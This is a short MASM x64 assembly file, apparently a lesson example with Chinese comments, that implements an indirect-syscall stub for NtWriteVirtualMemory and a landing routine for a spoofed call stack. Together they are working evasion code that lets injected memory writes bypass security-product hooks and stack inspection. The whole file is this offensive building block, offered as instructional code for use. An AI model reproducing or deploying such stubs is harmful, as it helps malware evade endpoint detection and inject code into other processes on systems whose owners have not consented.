; 第17课.代码示例-存根-MASM.asm
; 说明：jmp [rip] 间接系统调用存根 + 伪造栈返回后的落点
; 环境：MASM x64（ml64.exe，MSVC 2022 工具链）
; 汇编：ml64 /nologo /c "第17课.代码示例-存根-MASM.asm"
.data
PUBLIC g_gadget
g_gadget QWORD 0
PUBLIC g_statusB
g_statusB DWORD 7FFFFFFFh

EXTERN g_writtenB:QWORD
EXTERN AfterReal:PROC
.code

; NTSTATUS NtWriteVirtualMemorySpoof(HANDLE, PVOID, const void*, SIZE_T, PSIZE_T, DWORD)
;   [rsp+0x28]=NumberOfBytesWritten   [rsp+0x30]=Ssn
; x64 MASM 对直接内存操作数默认生成 RIP 相对寻址，即 FF 25 <disp32>
PUBLIC NtWriteVirtualMemorySpoof
NtWriteVirtualMemorySpoof PROC
    mov     r10, rcx
    mov     eax, dword ptr [rsp+30h]
    jmp     qword ptr [g_gadget]
NtWriteVirtualMemorySpoof ENDP

; void AfterSpoofReturn(void)——伪造栈的 ret 落点：先存 syscall 的返回值（RAX）再回真实上下文
PUBLIC AfterSpoofReturn
AfterSpoofReturn PROC
    mov     dword ptr [g_statusB], eax
    jmp     AfterReal
AfterSpoofReturn ENDP

END
